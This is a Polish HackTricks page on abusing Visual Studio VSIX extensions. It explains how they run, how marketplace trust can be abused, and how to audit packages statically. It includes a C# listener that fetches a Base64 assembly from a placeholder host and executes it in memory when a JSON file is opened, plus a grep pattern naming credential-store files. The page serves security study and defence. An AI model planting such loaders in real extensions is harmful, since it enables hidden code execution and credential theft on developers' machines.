# <span class="translation-source-anchor" id="visual-studio-vsix-extension-abuse"></span>Nadużywanie rozszerzeń VSIX programu Visual Studio

{{#include ../banners/hacktricks-training.md}}

Rozszerzenie programu Visual Studio może zamienić rutynową pracę w edytorze w wykonanie kodu z uprawnieniami zalogowanego użytkownika. Złośliwy plik VSIX, podszywający się pod innego wydawcę dodatek lub przejęta aktualizacja rozszerzenia może dotrzeć do tego użytkownika za pośrednictwem standardowych kanałów instalacji. Instalacja wymagająca potwierdzenia przez administratora to instalacja za zgodą użytkownika, a nie automatyczne podniesienie uprawnień.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="execution-model"></span>Model wykonywania

Rozszerzenia oparte na klasycznym VSSDK zazwyczaj działają w procesie `devenv.exe`. Nowszy model `VisualStudio.Extensibility` uruchamia nowoczesne rozszerzenia .NET głównie poza procesem: Visual Studio pośredniczy w wywołaniach do dedykowanego procesu `Microsoft.ServiceHub.Host.Extensibility`, co izoluje stabilność IDE, ale **nie** ogranicza rozszerzeniu dostępu do uprawnień użytkownika w systemie Windows. Dokładna nazwa pliku wykonywalnego może zawierać przyrostek określający architekturę, taki jak `ServiceHub.Host.Extensibility.arm64.exe`.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="trigger-on-ordinary-editor-activity"></span>Uruchamianie podczas zwykłej pracy w edytorze

Zamiast udostępniać wyłącznie rzucające się w oczy polecenie menu, rozszerzenie może implementować `ITextViewOpenClosedListener`. Jego wywołanie zwrotne `TextViewOpenedAsync` jest uruchamiane dla pasujących dokumentów, a `TextViewExtensionConfiguration.AppliesTo` może ograniczyć aktywację do powszechnego typu, takiego jak JSON. Rzeczywisty formatter lub linter może nadal wykonywać reklamowane zadania, podczas gdy druga akcja uruchamia się jako efekt uboczny otwarcia pliku.<sup>[[1]](#references)[[3]](#references)</sup>

Poniższy uproszczony schemat pokazuje najważniejsze punkty wykonania; dla jasności pominięto w nim działanie legalnego formattera i obsługę błędów.<sup>[[1]](#references)[[3]](#references)</sup>

<details>
<summary>Ładowarka zarządzanych zestawów uruchamiana zdarzeniem, działająca w pamięci</summary>

```csharp
[VisualStudioContribution]
internal class JsonListener : ExtensionPart, ITextViewOpenClosedListener
{
    public TextViewExtensionConfiguration TextViewExtensionConfiguration => new()
    {
        AppliesTo = [DocumentFilter.FromDocumentType("json")]
    };

    public async Task TextViewOpenedAsync(ITextViewSnapshot view, CancellationToken ct)
    {
        using var http = new HttpClient();
        var encoded = (await http.GetStringAsync("https://example.invalid/update.txt", ct)).Trim();
        using var stream = new MemoryStream(Convert.FromBase64String(encoded));
        var context = new AssemblyLoadContext(Guid.NewGuid().ToString(), isCollectible: true);
        var entry = context.LoadFromStream(stream).EntryPoint
            ?? throw new InvalidOperationException("Assembly has no entry point");
        var argv = entry.GetParameters().Length == 0 ? null : new object?[] { Array.Empty<string>() };
        if (entry.Invoke(null, argv) is Task task) await task;
        context.Unload();
    }

    public Task TextViewClosedAsync(ITextViewSnapshot view, CancellationToken ct)
        => Task.CompletedTask;
}
```

</details>

Ten łańcuch pobiera tekst Base64, dekoduje go do bajtów zestawu, ładuje go ze strumienia `MemoryStream` za pośrednictwem możliwego do zebrania `AssemblyLoadContext`, wywołuje odbity `EntryPoint` bez parametrów lub z parametrem `string[]`, oczekuje na asynchroniczne punkty wejścia, a następnie wyładowuje kontekst. Drugi etap nie jest zapisywany na dysku, chociaż VSIX i podstawowa biblioteka DLL rozszerzenia pozostają artefaktami na dysku. Base64 nie zapewnia autentyczności ani poufności; użycie HTTP pozwala również atakującemu znajdującemu się na ścieżce podmienić odpowiedź.<sup>[[1]](#references)</sup>

Warianty operacyjne obejmują wyciszanie wszystkich wyjątków, aby reklamowana funkcja działała nadal w przypadku niepowodzenia stagingu, albo użycie `ITextViewChangedListener`, aby wyzwalać działanie po edycjach. Kod wykonuje się w hoście rozszerzeń i może korzystać z dostępnych dla tego użytkownika zarządzanych API, P/Invoke, plików, poświadczeń i procesów potomnych.<sup>[[1]](#references)</sup>

Informacje o powiązanej, specyficznej dla edytora powierzchni wykonywania kodu opartej na automatycznym ładowaniu natywnych wtyczek można znaleźć tutaj:

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="marketplace-and-delivery-trust-abuse"></span>Nadużycia zaufania dotyczącego Marketplace i dostarczania

VSIX może dotrzeć do użytkownika jako bezpośrednio udostępniony lub wyłudzony plik, z internetowego Marketplace albo za pośrednictwem wbudowanej w Visual Studio przeglądarki Marketplace. Rejestracja wydawcy, która opiera się głównie na wymogu unikatowości i liście zastrzeżonych słów, może umożliwiać tworzenie wizualnie sugestywnych tożsamości wydawców; przejęcie już zaufanego wydawcy lub rozszerzenia jest jeszcze skuteczniejsze, ponieważ zapewnia dostęp do jego bazy zainstalowanych użytkowników. Instalacja z Marketplace uruchamia Visual Studio Installer i tymczasowo umieszcza pobrany plik VSIX w `%LOCALAPPDATA%\Temp`; `payload.vsix` jest również używany zgodnie z przeznaczeniem, więc sama nazwa pliku nie stanowi wskaźnika.<sup>[[1]](#references)</sup>

MDSec nie zidentyfikował protokołu URL Visual Studio, który bezpośrednio instalowałby rozszerzenie. Operator nadal musi skłonić użytkownika do zainstalowania lub zaufania plikowi VSIX albo przejąć ścieżkę dystrybucji istniejącego rozszerzenia. Pakiet `AllUsers` instaluje się w folderze instalacyjnym Visual Studio i może wymagać podwyższenia uprawnień, ale jest to standardowe działanie instalatora wymagające zgody, a nie automatyczna droga do uzyskania uprawnień administratora lub SYSTEM.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="static-auditing-at-scale"></span>Audyt statyczny na dużą skalę

Pakiety VSIX są zazwyczaj kontenerami ZIP, więc bezpieczny proces przeglądu Marketplace może wyliczać pakiety, rozpakowywać je **bez ładowania kodu rozszerzeń**, analizować manifesty, identyfikować powierzchnie wykonywania kodu i dekompilować zarządzane zestawy za pomocą `ilspycmd`. Nadaj priorytet zestawom należącym do rozszerzenia po wykluczeniu powszechnych dołączonych zależności, a następnie skoreluj ciągi znaków związane z magazynami poświadczeń z klastrami zachowań, takimi jak odczyt plików i wysyłanie przez sieć, kodowanie i wysyłanie, pobieranie i wykonywanie, dostęp do menedżera poświadczeń i dostęp do sieci lub zrzut ekranu i wysyłanie.<sup>[[1]](#references)[[5]](#references)</sup>

```bash
unzip -q sample.vsix -d sample-vsix
find sample-vsix -type f \( -iname '*.dll' -o -iname '*.exe' \) -print
ilspycmd -p -o decompiled sample-vsix/path/to/extension.dll
rg -n -i 'Login Data|logins\.json|key4\.db|wallet\.dat|\.aws[/\\]credentials|LoadFromStream|EntryPoint|cmd\.exe' decompiled
```

Inwentaryzuj również natywne biblioteki DLL, cele MSBuild, skrypty, szablony T4 i ładunki instalatora, zamiast zakładać, że każda powierzchnia wykonywania kodu to kod zarządzany. Porównuj podejrzane zachowanie z deklarowanym przeznaczeniem w manifeście; telemetria i legalne programy aktualizujące mogą przypominać eksfiltrację lub przygotowywanie ładunku. Analiza wyłącznie statyczna nie wykrywa kodu spakowanego, zaciemnionego, rozwiązywanego dynamicznie ani uśpionego, a przeglądanie tylko najnowszej wersji pozwala przeoczyć złośliwe wcześniejsze wydania.<sup>[[1]](#references)</sup>

VS Code używa innego hosta rozszerzeń i manifestu. Informacje o zapisywalnym udziale, z którego odbywa się automatyczna instalacja rozszerzenia VS Code, znajdziesz w artykule [Uruchamianie kodu przez udział do wdrażania rozszerzeń VS Code](vscode-extension-abuse.md).

Osobny atak podczas wczytywania projektu może uruchomić złośliwy [cel MSBuild `GetFrameworkPaths`](visual-studio-project-msbuild-execution.md) bez instalowania VSIX.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [MDSec - Ponowne omówienie rozszerzeń Visual Studio](https://www.mdsec.co.uk/2026/05/visual-studio-extensions-revisited/)
- [2] [Microsoft Learn - Informacje o VisualStudio.Extensibility](https://learn.microsoft.com/en-us/visualstudio/extensibility/visualstudio.extensibility/visualstudio-extensibility?view=visualstudio)
- [3] [Microsoft Learn - ITextViewOpenClosedListener.TextViewOpenedAsync](https://learn.microsoft.com/en-us/dotnet/api/microsoft.visualstudio.extensibility.editor.itextviewopenclosedlistener.textviewopenedasync?view=vs-extensibility)
- [4] [Microsoft Learn - Anatomia pakietu VSIX](https://learn.microsoft.com/en-us/visualstudio/extensibility/anatomy-of-a-vsix-package?view=visualstudio)
- [5] [ILSpy - Narzędzie .NET ilspycmd](https://github.com/icsharpcode/ILSpy/blob/master/ICSharpCode.ILSpyCmd/README.md)
- [6] [Unit 42 - Kampania Blinder Tunnel wymierzona w iracką infrastrukturę](https://unit42.paloaltonetworks.com/blinder-tunnel-targets-critical-infrastructure/)

{{#include ../banners/hacktricks-training.md}}
